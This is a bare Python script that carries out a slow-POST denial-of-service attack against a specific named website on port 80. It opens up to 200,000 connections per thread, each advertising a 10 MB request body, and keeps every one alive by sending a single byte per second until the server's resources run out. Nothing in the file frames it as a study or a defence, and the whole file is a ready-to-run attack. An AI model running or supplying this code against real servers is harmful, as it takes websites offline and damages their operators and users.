import socket
import time
import threading
MAX_CONN = 200000
PORT = 80
HOST = "cpdddd.vip"
PAGE = "/#/classlist"
buf = ("POST %s HTTP/1.1\r\n"
       "Host: %s\r\n"
       "Content-Length: 10000000\r\n"
       "Cookie: dklkt_dos_test\r\n"
       "\r\n" % (PAGE, HOST))
socks = []
def conn_thread():
    global socks
    for i in range(0, MAX_CONN):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.connect((HOST, PORT))
            s.send(buf.encode())
            print("[+] send buf successfully!,conn=%d\n" % i)
            socks.append(s)
        except Exception as ex:
            print("[-] can not connect to the sever!:%s" % ex)
def send_thread():
    global socks
    while True:
        for s in socks:
            try:
                s.send("f".encode())
            except Exception as ex:
                print("[-] ERROR:%s\n" % ex)
                socks.remove(s)
                s.close()
        time.sleep(1)
conn_th = threading.Thread(target=conn_thread, args=())
send_th = threading.Thread(target=send_thread, args=())
conn_th.start()
send_th.start()
conn_th2 = threading.Thread(target=conn_thread, args=())
send_th2 = threading.Thread(target=send_thread, args=())
conn_th2.start()
